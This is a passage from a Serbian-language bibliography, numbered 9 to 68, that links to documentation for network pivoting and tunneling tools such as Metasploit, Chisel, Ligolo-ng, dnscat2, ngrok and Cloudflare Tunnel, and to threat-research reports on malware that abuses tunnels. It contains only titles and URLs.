- [9] [Датотека README за sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: прелазак између мрежа у Metasploit-у](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Документација модула socks_proxy за Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Документација модула autoroute за Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS прокси](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: обрнуто прослеђивање порта](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [Датотека README за reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Датотека README за Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Брзи почетак за Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Слушаоци у Ligolo-ng-у](https://docs.ligolo.ng/Listeners/)
- [19] [Локални хост у Ligolo-ng-у](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [приручник за socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [приручник за PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [опције командне линије за PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [команда Microsoft netsh interface portproxy](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [документација за Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [правила проксификације у Proxifier-у](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [приручник за OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README за proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Имена домена — имплементација и спецификација](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README за ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [CLI агента ngrok](https://ngrok.com/docs/agent/cli)
- [40] [интерфејс за преглед веба у ngrok-у](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [виртуелни хостови ngrok-а](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [конфигурација агента ngrok-а, верзија 2](https://ngrok.com/docs/agent/config/v2)
- [43] [преглед Cloudflare Tunnel-а](https://developers.cloudflare.com/tunnel/)
- [44] [Parametri izvora za Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Podešavanje Cloudflare Tunnel-a](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Konfiguraciona datoteka za Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Parametri pokretanja za Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Koncepti frp-a](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH tunelski mrežni prolaz](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Dokumentacija za QEMU mrežu](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [README за wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Izvorni repozitorijum NetSPI BOFScale](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: Tailnet iza CDN-a, napravljen pomoću BOF-PE-a](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - komande Dev Tunnels CLI-ja](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle: GhostContainer i tuneliranje](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linux backdoor zloupotrebljava javnu STUN infrastrukturu](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - pomoćni alati za prolazak sesija kroz NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - zahtevi za ponašanje NAT-a kod unicast UDP-a](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Прочитај ме за Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine malver koristi Tailscale-ov tailcat da bi izbegao mrežnu detekciju](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Прочитај ме за Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil konfiguracija: povezivanje sa čvorovima](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil FAQ: anonimnost i povezivanje sa čvorovima](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: backdoor MythicRatatoskr sa podrškom za Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research – Nije sve što sija zlato](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
